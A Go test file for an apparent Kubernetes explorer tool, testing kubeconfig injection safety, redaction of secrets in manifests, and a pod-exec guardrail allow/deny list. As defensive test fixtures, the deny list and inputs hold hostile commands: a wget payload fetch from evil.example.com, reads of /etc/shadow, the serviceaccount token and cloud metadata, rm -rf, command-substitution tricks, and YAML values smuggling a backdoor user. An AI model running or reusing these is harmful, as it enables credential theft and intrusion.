package explorer_test

import (
	"errors"
	"fmt"
	"net"
	"strings"
	"testing"
	"time"

	"github.com/bugosvi/Opencube/internal/domain"
	"github.com/bugosvi/Opencube/internal/explorer"
	"github.com/bugosvi/Opencube/internal/sidecar"
	"gopkg.in/yaml.v3"
)

func sampleClusterData() explorer.ClusterData {
	now := time.Date(2026, 11, 28, 1, 30, 0, 0, time.UTC)
	cls := &domain.Cluster{
		ID:             "cls-prod-1",
		TenantID:       "tenant-payments",
		Name:           "prod-payments-eks",
		Distribution:   "eks",
		Environment:    "production",
		OnboardingPath: "import",
		APIServerURL:   "https://prod-payments.eks.amazonaws.com:6443",
		Status:         "healthy",
		GitBinding: &domain.GitBinding{
			ClusterID:    "cls-prod-1",
			Provider:     domain.GitProviderGitHub,
			Topology:     domain.GitTopologyRepoPerCluster,
			RepoURL:      "https://github.com/acme/prod-payments-gitops.git",
			BaseBranch:   "main",
			ManifestRoot: "workloads",
		},
		ArgoBinding: &domain.ArgoBinding{
			ClusterID:       "cls-prod-1",
			Mode:            "byo",
			ApplicationName: "prod-payments-workloads",
			SyncStatus:      "Synced",
			HealthStatus:    "Healthy",
		},
		AgentStatus: &domain.AgentStatus{
			AgentID:       "agent-cls-prod-1",
			ClusterID:     "cls-prod-1",
			Version:       "v0.3.0",
			K8sVersion:    "v1.31.2-eks",
			NodeCount:       4,
			Status:          "healthy",
			LastHeartbeatAt: now.Add(-15 * time.Second),
		},
		CAPISpec: &domain.CAPIClusterSpec{
			InfraProvider:     "aws",
			ClusterClassName:  "opencube-rke2-hardened-v1",
			KubernetesVersion: "v1.31.2+rke2r1",
			ControlPlaneNodes: 3,
			WorkerNodes:       3,
			Region:            "us-east-1",
			InstanceType:      "m6i.xlarge",
			Namespace:         "capi-clusters",
		},
		CreatedAt: now.Add(-72 * time.Hour),
		UpdatedAt: now,
	}

	return explorer.ClusterData{
		Cluster: cls,
		Now:     now,
		Runbooks: []domain.Runbook{
			{
				ID:                "rb-payments-oom",
				TenantID:          "tenant-payments",
				Name:              "payments-oom-rightsize",
				Description:       "Rightsize memory for payments workloads on OOMKilled",
				ClusterID:         "cls-prod-1",
				SignalTypes:       []string{"OOMKilled"},
				NamespacePattern:  "payments*",
				Action:            "rightsize-memory",
				PatchStrategy:     "auto",
				PatchParams:       map[string]string{"memory_bump_percent": "50"},
				Confidence:        0.95,
				Priority:          200,
				SignatureVerified: true,
				Enabled:           true,
				CreatedAt:         now.Add(-24 * time.Hour),
				UpdatedAt:         now.Add(-24 * time.Hour),
			},
		},
		Policies: []domain.GuardrailPolicy{
			{
				ID:          "pol-ns-deny",
				TenantID:    "tenant-payments",
				Name:        "lock-pci-vault",
				Scope:       domain.PolicyScopeNamespace,
				ClusterID:   "cls-prod-1",
				Namespace:   "pci-vault",
				Effect:      domain.PolicyEffectDeny,
				Priority:    900,
				Description: "Deny autonomous mutations in pci-vault",
			},
			{
				ID:          "pol-propose",
				TenantID:    "tenant-payments",
				Name:        "payments-propose",
				Scope:       domain.PolicyScopeCluster,
				ClusterID:   "cls-prod-1",
				Effect:      domain.PolicyEffectPropose,
				Priority:    100,
				Description: "Require PR review on production workloads",
			},
		},
		Sidecars: []domain.SidecarBinding{
			{
				ID:           "sc-1",
				ClusterID:    "cls-prod-1",
				Namespace:    "payments",
				WorkloadKind: "Deployment",
				WorkloadName: "checkout-api",
				Enabled:      true,
				MetricsPort:  9090,
				LogTailLines: 200,
				CreatedAt:    now.Add(-2 * time.Hour),
				UpdatedAt:    now.Add(-2 * time.Hour),
			},
		},
		Signals: []domain.Signal{
			{
				ID:           "sig-oom-1",
				ClusterID:    "cls-prod-1",
				Source:       "kubernetes",
				Type:         "OOMKilled",
				Severity:     domain.SeverityCritical,
				Namespace:    "payments",
				Kind:         "Deployment",
				ResourceName: "checkout-api",
				Message:      "Container checkout-api terminated with exit code 137 (OOMKilled at 512Mi)",
				ObservedAt:   now.Add(-4 * time.Minute),
			},
		},
		Incidents: []domain.Incident{
			{
				ID:           "inc-1",
				ClusterID:    "cls-prod-1",
				Status:       "open",
				Severity:     domain.SeverityCritical,
				Namespace:    "payments",
				ResourceKind: "Deployment",
				ResourceName: "checkout-api",
				SignalType:   "OOMKilled",
				SignalCount:  2,
				Summary:      "Repeated OOMKilled restarts on payments/checkout-api",
				RCA: &domain.RCAReport{
					Provider:          "deterministic-fallback",
					Model:             "rules-v1",
					Summary:           "Memory limit 512Mi saturated during checkout spike",
					RootCause:         "Container RSS exceeded cgroup 512Mi ceiling",
					Confidence:        0.92,
					RecommendedAction: "bump_memory_limit",
					AnalyzedAt:        now.Add(-3 * time.Minute),
				},
				CreatedAt: now.Add(-5 * time.Minute),
				UpdatedAt: now.Add(-3 * time.Minute),
			},
		},
		Proposals: []domain.Proposal{
			{
				ID:            "prop-1",
				TenantID:      "tenant-payments",
				ClusterID:     "cls-prod-1",
				IncidentID:    "inc-1",
				Title:        "Increase memory limit on payments/checkout-api to 768Mi",
				Status:       domain.ProposalStatusProposed,
				Effect:       domain.PolicyEffectPropose,
				Namespace:    "payments",
				ResourceKind: "Deployment",
				ResourceName: "checkout-api",
				Action:       "rightsize-memory",
				FilePath:     "workloads/payments/checkout-api.yaml",
				Confidence:   0.92,
				CreatedAt:     now.Add(-2 * time.Minute),
				UpdatedAt:     now.Add(-2 * time.Minute),
			},
		},
		GitManifests: map[string]string{
			"workloads/ledger/settlement-sync.yaml": `apiVersion: apps/v1
kind: Deployment
metadata:
  name: settlement-sync
  namespace: ledger
spec:
  replicas: 2
  template:
    spec:
      containers:
        - name: settlement-sync
          image: ghcr.io/acme/settlement-sync:v2.1.0
          resources:
            requests:
              cpu: 300m
            limits:
              memory: 1Gi
`,
		},
	}
}

func TestBuildKubeconfig_YAMLAndInjectionSafety(t *testing.T) {
	injectedActor := "sre@acme.io\nusers:\n- name: backdoor\n  user:\n    token: hub-super-secret-key"
	injectedIssuer := "https://idp.acme.io\nclusters:\n- name: injected"

	cls := &domain.Cluster{
		ID:           "cls-inject-test",
		TenantID:     "tenant-a",
		Name:         "prod-cluster",
		Distribution: "rke2",
		Environment:  "production",
	}

	exp, err := explorer.BuildKubeconfig(cls, explorer.KubeconfigOptions{
		PublicHubURL:  "https://hub.opencube.local:8443",
		OIDCIssuerURL: injectedIssuer,
		OIDCClientID:  "opencube-cli\nusers:\n- name: backdoor\n  user:\n    token: " + injectedActor,
	})
	if err != nil {
		t.Fatalf("BuildKubeconfig failed: %v", err)
	}

	if exp.Filename != "prod-cluster-kubeconfig.yaml" {
		t.Fatalf("unexpected filename: %s", exp.Filename)
	}

	var parsed map[string]any
	if err := yaml.Unmarshal([]byte(exp.KubeconfigYAML), &parsed); err != nil {
		t.Fatalf("exported kubeconfig is not valid YAML: %v", err)
	}
	if parsed["apiVersion"] != "v1" || parsed["kind"] != "Config" {
		t.Fatalf("unexpected kubeconfig GVK: %#v", parsed)
	}
	if parsed["current-context"] != "opencube-prod-cluster" {
		t.Fatalf("unexpected current-context: %v", parsed["current-context"])
	}

	clustersList, ok := parsed["clusters"].([]any)
	if !ok || len(clustersList) != 1 {
		t.Fatalf("expected exactly 1 cluster entry (no YAML injection), got %#v", parsed["clusters"])
	}
	c0 := clustersList[0].(map[string]any)
	cSpec := c0["cluster"].(map[string]any)
	if cSpec["server"] != "https://prod-cluster.k8s.opencube.local:6443" {
		t.Fatalf("unexpected fallback server URL: %v", cSpec["server"])
	}

	usersList, ok := parsed["users"].([]any)
	if !ok || len(usersList) != 1 {
		t.Fatalf("expected exactly 1 user entry (no YAML injection), got %#v", parsed["users"])
	}
	u0 := usersList[0].(map[string]any)
	uSpec := u0["user"].(map[string]any)
	for _, forbiddenKey := range []string{"token", "password", "client-key-data", "client-key"} {
		if _, exists := uSpec[forbiddenKey]; exists {
			t.Fatalf("kubeconfig user block must never embed static credential field %q", forbiddenKey)
		}
	}
	if _, hasExec := uSpec["exec"]; !hasExec {
		t.Fatalf("expected OIDC exec plugin configuration on kubeconfig user")
	}
}

func TestBuildExplorerResources_WorkloadsNamespacesServicesSummary(t *testing.T) {
	data := sampleClusterData()

	sum := explorer.BuildSummary(data)
	if sum.NodeCount != 4 || sum.ReadyNodes != 4 {
		t.Fatalf("expected 4 ready nodes, got %d/%d", sum.ReadyNodes, sum.NodeCount)
	}
	if sum.CRDCount != 9 {
		t.Fatalf("expected 9 CRDs, got %d", sum.CRDCount)
	}
	if sum.OpenIncidents != 1 || sum.SidecarCount != 1 {
		t.Fatalf("expected 1 open incident and 1 sidecar, got inc=%d sc=%d", sum.OpenIncidents, sum.SidecarCount)
	}

	nsList := explorer.BuildNamespaces(data)
	nsByName := map[string]explorer.NamespaceInfo{}
	for _, ns := range nsList {
		nsByName[ns.Name] = ns
	}
	for _, expectedNS := range []string{"default", "payments", "kube-system", "argocd", "opencube-system", "ledger", "pci-vault"} {
		if _, ok := nsByName[expectedNS]; !ok {
			t.Fatalf("expected namespace %q in explorer namespaces", expectedNS)
		}
	}
	if !nsByName["kube-system"].Protected || !nsByName["pci-vault"].Protected {
		t.Fatalf("expected kube-system and policy-denied pci-vault to be marked protected")
	}
	if nsByName["payments"].SidecarCount != 1 {
		t.Fatalf("expected payments namespace sidecar_count=1, got %d", nsByName["payments"].SidecarCount)
	}

	wv := explorer.BuildWorkloads(data)
	var checkoutDep *explorer.WorkloadDeployment
	var ledgerDep *explorer.WorkloadDeployment
	for i := range wv.Deployments {
		d := &wv.Deployments[i]
		if d.Namespace == "payments" && d.Name == "checkout-api" {
			checkoutDep = d
		}
		if d.Namespace == "ledger" && d.Name == "settlement-sync" {
			ledgerDep = d
		}
	}
	if checkoutDep == nil {
		t.Fatal("expected payments/checkout-api deployment")
	}
	if checkoutDep.Status != "OOMKilled" {
		t.Fatalf("expected checkout-api status OOMKilled from active incident, got %s", checkoutDep.Status)
	}
	if !checkoutDep.HasSidecar || !strings.Contains(checkoutDep.ManifestYAML, sidecar.SidecarContainerName) {
		t.Fatalf("expected checkout-api to include attached sidecar container in manifest YAML")
	}
	if ledgerDep == nil || ledgerDep.Image != "ghcr.io/acme/settlement-sync:v2.1.0" {
		t.Fatalf("expected bound GitOps manifest workload ledger/settlement-sync, got %#v", ledgerDep)
	}

	svcs := explorer.BuildServices(data)
	if len(svcs) < 5 {
		t.Fatalf("expected services derived from workloads + kubernetes default, got %d", len(svcs))
	}

	evts := explorer.BuildEvents(data)
	foundOOMSignal := false
	for _, ev := range evts {
		if ev.Reason == "OOMKilled" && strings.Contains(ev.Message, "exit code 137") {
			foundOOMSignal = true
			break
		}
	}
	if !foundOOMSignal {
		t.Fatal("expected real OOMKilled signal to surface in explorer events")
	}
}

func TestBuildCRDsAndInstances(t *testing.T) {
	data := sampleClusterData()
	crds := explorer.BuildCRDs(data)
	if len(crds) != 9 {
		t.Fatalf("expected 9 CRDs, got %d", len(crds))
	}

	expectedNames := []string{
		"guardrailpolicies.opencube.io",
		"runbooks.opencube.io",
		"clusterregistrations.opencube.io",
		"proposals.opencube.io",
		"sidecarinjects.opencube.io",
		"applications.argoproj.io",
		"appprojects.argoproj.io",
		"clusters.cluster.x-k8s.io",
		"clusterclasses.cluster.x-k8s.io",
	}
	for _, name := range expectedNames {
		instResp, err := explorer.BuildCRDInstances(data, name)
		if err != nil {
			t.Fatalf("BuildCRDInstances(%s) failed: %v", name, err)
		}
		if instResp.CRD.Name != name || instResp.CRD.Kind == "" || instResp.CRD.Group == "" {
			t.Fatalf("expected populated CRD metadata on response for %s, got %#v", name, instResp.CRD)
		}
		if len(instResp.Instances) == 0 {
			t.Fatalf("expected at least 1 live instance for %s", name)
		}
		for _, item := range instResp.Instances {
			if strings.TrimSpace(item.Age) == "" {
				t.Fatalf("expected non-empty Age on CR instance %s/%s", name, item.Name)
			}
			var doc map[string]any
			if err := yaml.Unmarshal([]byte(item.ManifestYAML), &doc); err != nil {
				t.Fatalf("invalid YAML on CR instance %s/%s: %v", name, item.Name, err)
			}
			if doc["kind"] == nil || doc["apiVersion"] == nil {
				t.Fatalf("missing kind/apiVersion in CR YAML for %s", name)
			}
		}
	}

	if _, err := explorer.BuildCRDInstances(data, "nonexistent.example.com"); !errors.Is(err, explorer.ErrCRDNotFound) {
		t.Fatalf("expected ErrCRDNotFound, got %v", err)
	}
}

func TestBuildWorkloads_ManifestSecretRedactionSidecarPreservationAndIPv4Safety(t *testing.T) {
	data := sampleClusterData()
	data.GitManifests["workloads/payments/checkout-api.yaml"] = `apiVersion: apps/v1
kind: Deployment
metadata:
  name: checkout-api
  namespace: payments
  annotations:
    kubectl.kubernetes.io/last-applied-configuration: '{"secret":"super-secret-last-applied"}'
    team.acme.io/owner: payments-platform
spec:
  replicas: 2
  template:
    metadata:
      labels:
        app: checkout-api
        custom-gitops-label: preserved
    spec:
      containers:
        - name: checkout-api
          image: ghcr.io/acme/checkout-api:v9.9.9
          env:
            - name: LOG_LEVEL
              value: info
            - name: STRIPE_API_KEY
              value: sk_live_supersecret12345
            - name: DB_PASSWORD
              value: hunter2-prod-password
            - name: INLINE_JWT
              value: eyJhbGciOiJIUzI1NiJ9.payload.sig
            - name: DB_URL
              value: postgres://admin:secretpass@db.internal:5432/payments
            - name: SECRET_REF
              valueFrom:
                secretKeyRef:
                  name: checkout-secrets
                  key: signing-key
`
	// Also test Argo CRD API server sanitization
	data.Cluster.APIServerURL = "https://user:pass@evil.example.com:6443\ninjected"

	wv := explorer.BuildWorkloads(data)
	var checkoutDep *explorer.WorkloadDeployment
	for i := range wv.Deployments {
		if wv.Deployments[i].Namespace == "payments" && wv.Deployments[i].Name == "checkout-api" {
			checkoutDep = &wv.Deployments[i]
			break
		}
	}
	if checkoutDep == nil {
		t.Fatal("expected checkout-api deployment")
	}
	if !checkoutDep.HasSidecar {
		t.Fatal("expected checkout-api to have sidecar enabled")
	}
	for _, secretVal := range []string{"super-secret-last-applied", "sk_live_supersecret12345", "hunter2-prod-password", "eyJhbGciOiJIUzI1NiJ9", "secretpass"} {
		if strings.Contains(checkoutDep.ManifestYAML, secretVal) {
			t.Fatalf("manifest_yaml leaked sensitive literal %q:\n%s", secretVal, checkoutDep.ManifestYAML)
		}
	}
	if strings.Contains(checkoutDep.ManifestYAML, "last-applied-configuration") {
		t.Fatalf("expected kubectl.kubernetes.io/last-applied-configuration to be stripped")
	}
	for _, expected := range []string{
		"[REDACTED]",
		"LOG_LEVEL",
		"value: info",
		"secretKeyRef",
		"custom-gitops-label: preserved",
		"ghcr.io/acme/checkout-api:v9.9.9",
		sidecar.SidecarContainerName,
		sidecar.AnnotationInject,
	} {
		if !strings.Contains(checkoutDep.ManifestYAML, expected) {
			t.Fatalf("expected %q in sanitized + sidecar-injected manifest YAML:\n%s", expected, checkoutDep.ManifestYAML)
		}
	}

	// Verify Argo Application / AppProject sanitize malicious APIServerURL
	for _, crdName := range []string{"applications.argoproj.io", "appprojects.argoproj.io"} {
		res, err := explorer.BuildCRDInstances(data, crdName)
		if err != nil || len(res.Instances) != 1 {
			t.Fatalf("BuildCRDInstances(%s): err=%v len=%d", crdName, err, len(res.Instances))
		}
		if strings.Contains(res.Instances[0].ManifestYAML, "evil.example.com") {
			t.Fatalf("expected unsafe APIServerURL to be sanitized in %s:\n%s", crdName, res.Instances[0].ManifestYAML)
		}
		if !strings.Contains(res.Instances[0].ManifestYAML, "https://kubernetes.default.svc") {
			t.Fatalf("expected fallback destination server in %s:\n%s", crdName, res.Instances[0].ManifestYAML)
		}
	}

	// Verify >250 pods never produce invalid IPv4 octets (>255)
	manyData := sampleClusterData()
	for i := 0; i < 130; i++ {
		wlName := fmt.Sprintf("svc-%03d", i)
		manyData.GitManifests[fmt.Sprintf("workloads/load/%s.yaml", wlName)] = fmt.Sprintf(
			"apiVersion: apps/v1\nkind: Deployment\nmetadata:\n  name: %s\n  namespace: load\nspec:\n  replicas: 2\n",
			wlName,
		)
	}
	manyWV := explorer.BuildWorkloads(manyData)
	if len(manyWV.Pods) < 260 {
		t.Fatalf("expected >= 260 pods to exercise octet wraparound, got %d", len(manyWV.Pods))
	}
	for _, p := range manyWV.Pods {
		if net.ParseIP(p.IP) == nil {
			t.Fatalf("pod %s has invalid IPv4 address %q", p.Name, p.IP)
		}
	}
}

func TestBuildPodLogs_FilteringTailTimestampsAndSidecar(t *testing.T) {
	data := sampleClusterData()
	wv := explorer.BuildWorkloads(data)

	var checkoutPod string
	for _, p := range wv.Pods {
		if p.Namespace == "payments" && p.WorkloadName == "checkout-api" {
			checkoutPod = p.Name
			break
		}
	}
	if checkoutPod == "" {
		t.Fatal("expected pod for payments/checkout-api")
	}

	// Default primary container logs include real OOMKilled signal & sidecar container list
	logsResp, err := explorer.BuildPodLogs(data, explorer.PodLogOptions{
		Namespace:  "payments",
		Pod:        checkoutPod,
		Timestamps: true,
	})
	if err != nil {
		t.Fatalf("BuildPodLogs failed: %v", err)
	}
	if len(logsResp.Containers) != 2 || logsResp.Containers[1] != sidecar.SidecarContainerName {
		t.Fatalf("expected primary + sidecar containers, got %v", logsResp.Containers)
	}
	if len(logsResp.Lines) == 0 || logsResp.Lines[0].Timestamp == "" {
		t.Fatalf("expected timestamped log lines, got %#v", logsResp.Lines)
	}

	// Search filter (case-insensitive) + timestamps=false + tail=1
	filtered, err := explorer.BuildPodLogs(data, explorer.PodLogOptions{
		Namespace:  "payments",
		Pod:        checkoutPod,
		Search:     "oomkilled",
		Tail:       1,
		TailWasSet: true,
		Timestamps: false,
	})
	if err != nil {
		t.Fatalf("BuildPodLogs filtered failed: %v", err)
	}
	if len(filtered.Lines) != 1 {
		t.Fatalf("expected tail=1 to return 1 matching line, got %d", len(filtered.Lines))
	}
	if filtered.Lines[0].Timestamp != "" {
		t.Fatalf("expected empty timestamp when Timestamps=false, got %q", filtered.Lines[0].Timestamp)
	}
	if !strings.Contains(strings.ToLower(filtered.Lines[0].Message), "oomkilled") {
		t.Fatalf("expected OOMKilled match, got %q", filtered.Lines[0].Message)
	}

	// Sidecar container logs
	scLogs, err := explorer.BuildPodLogs(data, explorer.PodLogOptions{
		Namespace:  "payments",
		Pod:        checkoutPod,
		Container:  sidecar.SidecarContainerName,
		Timestamps: true,
	})
	if err != nil {
		t.Fatalf("BuildPodLogs sidecar failed: %v", err)
	}
	if scLogs.Container != sidecar.SidecarContainerName || len(scLogs.Lines) < 3 {
		t.Fatalf("expected sidecar observer logs, got %#v", scLogs)
	}

	// Invalid DNS-1123 inputs rejected
	if _, err := explorer.BuildPodLogs(data, explorer.PodLogOptions{Namespace: "../bad", Pod: checkoutPod}); err == nil {
		t.Fatal("expected DNS-1123 error on invalid namespace")
	}
}

func TestEvaluatePodExec_GuardrailAllowlistVsDeny(t *testing.T) {
	data := sampleClusterData()

	allowCmds := []string{
		"help",
		"whoami",
		"id",
		"hostname",
		"pwd",
		"uname -a",
		"uptime",
		"date",
		"env",
		"printenv",
		"printenv POD_NAME",
		"ps aux",
		"top",
		"top -bn1",
		"top -b -n 1",
		"free -m",
		"df -h",
		"ls -la",
		"ls /var",
		"ls /var/log",
		"cat /etc/os-release",
		"cat /proc/meminfo",
		"netstat -tuln",
		"ss -tuln",
		"curl -s http://localhost:8080/healthz",
		"curl localhost:8080/healthz",
		"echo diagnostic-ok",
	}

	for _, cmd := range allowCmds {
		res, err := explorer.EvaluatePodExec(data, "payments", "checkout-api-6b8f9c7d4-x2k9p", "", cmd)
		if err != nil {
			t.Fatalf("EvaluatePodExec(%q) returned unexpected validation error: %v", cmd, err)
		}
		if !res.Allowed || res.GuardrailEffect != domain.PolicyEffectRuntimeAllowlist || res.ExitCode != 0 {
			t.Fatalf("expected %q to be ALLOWED (exit 0, runtime-allowlist), got %#v", cmd, res)
		}
		if strings.TrimSpace(res.Stdout) == "" {
			t.Fatalf("expected non-empty stdout for %q", cmd)
		}
	}

	// Verify distinct ls outputs for /var vs /var/log and custom sidecar metrics port in curl
	lsVar, err := explorer.EvaluatePodExec(data, "payments", "checkout-api-6b8f9c7d4-x2k9p", "", "ls /var")
	if err != nil || !lsVar.Allowed {
		t.Fatalf("ls /var failed: err=%v res=%#v", err, lsVar)
	}
	lsVarLog, err := explorer.EvaluatePodExec(data, "payments", "checkout-api-6b8f9c7d4-x2k9p", "", "ls /var/log")
	if err != nil || !lsVarLog.Allowed {
		t.Fatalf("ls /var/log failed: err=%v res=%#v", err, lsVarLog)
	}
	if lsVar.Stdout == lsVarLog.Stdout {
		t.Fatalf("expected distinct ls outputs for /var and /var/log, both returned %q", lsVar.Stdout)
	}

	customSidecarData := sampleClusterData()
	customSidecarData.Sidecars[0].MetricsPort = 9191
	scCurl, err := explorer.EvaluatePodExec(customSidecarData, "payments", "checkout-api-6b8f9c7d4-x2k9p", "", "curl -s http://127.0.0.1:9191/metrics")
	if err != nil || !scCurl.Allowed || !strings.Contains(scCurl.Stdout, "9191") {
		t.Fatalf("expected curl to custom sidecar port 9191 to be allowed, got err=%v res=%#v", err, scCurl)
	}

	denyCmds := []string{
		"rm -rf /tmp",
		"kill -9 1",
		"kubectl delete pod checkout-api",
		"chmod 777 /app",
		"chown root:root /app",
		"mv /app/config.yaml /tmp/x",
		"cp /app/config.yaml /tmp/x",
		"sed -i s/8080/9090/g /app/config.yaml",
		"wget https://evil.example.com/payload.sh",
		"sh -c whoami",
		"env sh",
		"env PATH",
		"printenv POD_NAME HOME",
		"top 1",
		"top -n 1",
		"top -b -n 2",
		"ls /app /tmp",
		"ls /var/run/secrets",
		"ls /app/../etc",
		"echo $HOME",
		"echo *.yaml",
		`echo foo\nbar`,
		"echo (sub)",
		"echo !bang",
		"echo ~root",
		"ps; rm -rf /tmp",
		"whoami && id",
		"env | head -n 5",
		"echo `id`",
		"echo $(whoami)",
		"echo pwned > /tmp/x",
		"cat < /etc/passwd",
		"cat /etc/shadow",
		"cat /var/run/secrets/kubernetes.io/serviceaccount/token",
		"curl http://169.254.169.254/latest/meta-data/",
		"curl -X POST http://localhost:8080/healthz",
	}

	for _, cmd := range denyCmds {
		res, err := explorer.EvaluatePodExec(data, "payments", "checkout-api-6b8f9c7d4-x2k9p", "", cmd)
		if err != nil {
			t.Fatalf("EvaluatePodExec(%q) returned unexpected validation error instead of Guardrail deny: %v", cmd, err)
		}
		if res.Allowed || res.GuardrailEffect != domain.PolicyEffectDeny || res.ExitCode != 126 {
			t.Fatalf("expected %q to be DENIED (exit 126, effect=deny), got %#v", cmd, res)
		}
		if !strings.Contains(res.Reason, "Live cluster/pod mutations are blocked by OpenCube Guardrails") {
			t.Fatalf("expected clear Guardrail explanation on %q, got %q", cmd, res.Reason)
		}
	}

	// Control characters / newlines and >512 length must fail input validation
	if _, err := explorer.EvaluatePodExec(data, "payments", "checkout-api-6b8f9c7d4-x2k9p", "", "whoami\nrm -rf /"); err == nil {
		t.Fatal("expected newline in command to fail validation")
	}
	if _, err := explorer.EvaluatePodExec(data, "payments", "checkout-api-6b8f9c7d4-x2k9p", "", "echo "+strings.Repeat("a", 520)); err == nil {
		t.Fatal("expected >512 char command to fail validation")
	}
}
